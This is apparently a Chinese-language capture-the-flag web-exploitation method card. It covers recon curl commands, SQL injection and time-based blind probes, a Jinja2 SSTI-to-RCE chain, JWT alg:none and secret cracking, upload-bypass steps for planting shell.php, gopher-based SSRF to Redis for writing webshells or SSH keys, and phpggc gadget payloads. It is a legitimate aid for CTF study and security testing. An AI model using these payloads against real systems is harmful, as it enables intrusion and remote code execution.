# Web 方法卡

## 优先试探顺序

1. **输入点定位**：表单、URL 参数、Cookie、JSON body、HTTP 头（Referer/X-Forwarded-For/User-Agent）、文件上传。
2. **状态/鉴权边界**：未登录能到哪、登录后越权点（改 id/role）、JWT 结构（alg/kid/none）。
3. **响应差异**：合法 vs 非法输入的 status/长度/内容差 —— 这是盲注和逻辑洞的判据。

## 常用命令速查

```bash
# 技术栈指纹
curl -sI $URL | head -20; curl -s $URL | grep -iE "generator|framework|vue|react|next"

# 目录/接口发现（优先从 JS 里抠，别盲扫）
curl -s $URL | grep -oE '(src|href)="[^"]*\.js[^"]*"' | cut -d'"' -f2 | sort -u
# 拿到 JS 后：grep -oE '"/api/[a-zA-Z0-9_/-]+"' app.js | sort -u

# 参数回显测试（XSS/注入第一探）
curl -sG "$URL" --data-urlencode "q=<svg/onload=alert(1)>" | grep -o "<svg[^>]*"
curl -s "$URL?id=1'" -o r1.html; curl -s "$URL?id=1%27" -o r2.html; diff <(wc -c <r1.html) <(wc -c <r2.html)
```

## 漏洞速查

### SQL 注入判真（先看响应差异再上工具）
- 数字型：`id=1 and 1=1` vs `id=1 and 1=2` 页面必须**有差异**。
- 字符型：`' and '1'='1` vs `' and '1'='2`。
- 时间盲注：`id=1 and sleep(3)-- -` 计时差 > 2s 可信（跑 2 次排除抖动）。
- 报错型优先：单引号触发 SQL 错误页 → 直接 `union select` 或 `extractvalue(1,concat(0x7e,(select ...)))`。
- 有 sqlmap 时：`sqlmap -u "$URL" --batch --level 1` 先跑，慢再手动。

### 模板注入 SSTI 判别链（一次区分引擎）
`{{7*7}}` → 49 说明 Jinja2/Twig；`${7*7}` → Java EL；`<%= 7*7 %>` → ERB。
Jinja2 RCE：`{{ ''.__class__.__mro__[1].__subclasses__() }}` 找 `subprocess.Popen` 索引后调用。

### 反序列化
- PHP：`O:8:"stdClass":` 特征、`unserialize` 参数可控点；phar 反序列化看文件操作函数。
- Java：`rO0AB` base64 头、`H4sIA` gzip 头；ysoserial 生成 payload 需要本地 jar 环境。

### JWT 攻击
```bash
# 解析：echo $JWT | cut -d. -f2 | base64 -d 2>/dev/null | base64 -d
# alg:none：直接改头和 payload，去掉第三段。
# 弱密钥：hashcat -a 0 jwt.txt jwt_secrets.txt  或 python3 jwt_tool.py $JWT -C -d wordlist
```

### 文件上传绕过顺序
改 Content-Type → 改后缀双写 (`shell.php.jpg`) → 大小写 (`PhP`) → 截断 (%00, PHP<5.3) → .htaccess → 竞态上传。

### SSRF → 内网（gopher 是核心跳板）
```bash
# SSRF 有协议/主机过滤时: http→file→gopher 逐个试; 遗漏 gopher 是经典配置
# gopher 打 Redis(写 webshell/计划任务/SSH key):
curl "http://site/proxy?url=gopher://127.0.0.1:6379/_%0D%0A..."   # payload 双重 URL 编码
# gopher 打内网 HTTP: gopher://127.0.0.1:8080/_POST /api HTTP/1.1%0D%0AHost:...%0D%0A%0D%0Abody
# 仅允许环回的 SSRF: 内网 Redis/管理服务/转发接口都可达 → 先 nmap 环回再逐个打
```

### PHP 反序列化 POP 链（Session 污染入口）
```bash
# 找链: composer 依赖是金矿 —— grep -r "__destruct\|__wakeup\|__toString" vendor/ | head
# phpggc 先跑: phpggc -u 在已装依赖里列现成 gadget chain
phpggc Monolog/RCE1 system 'id'
# Session 污染入口: SSRF 打 Redis → 改 session 序列化器 php_serial/phpserialize 一致性
# session 内对象键: $_SESSION 默认 'session.serialize_handler=php' — 与应用 unserialize 入口对齐
```

### 组合长链方法论（现代强网杯 Web 主流）
组合题的分数在"边界串联"不在单点：把系统的**信任边界逐个列成表**（执行器↔路由声明、缓存↔业务语义、发布身份↔真实认证、容器↔内网服务），问"每条边界两侧的假设分别是什么、哪个假设能被前一步的产物击穿"。入口探针用只读操作（参数变化→条数变化的对照），不产生写入反复试错。配合 [chaining.md](chaining.md) 的 chain_state.json 落盘每一步。

## 判坑

- 响应长度差 **小于 20 字节** 的 boolean 盲注多半是参数值被回显导致的假差异，换布尔条件再对照。
- 302 不一定是成功，看 Location 与 Set-Cookie。
- WAF 拦截特征：固定 JSON 错误/固定跳转页/SSL 重置。先小 payload 探 WAF 规则，再全量打。
- 前端有验证码的登录点：验证码通常只是前端校验，删参数/置空再发包。
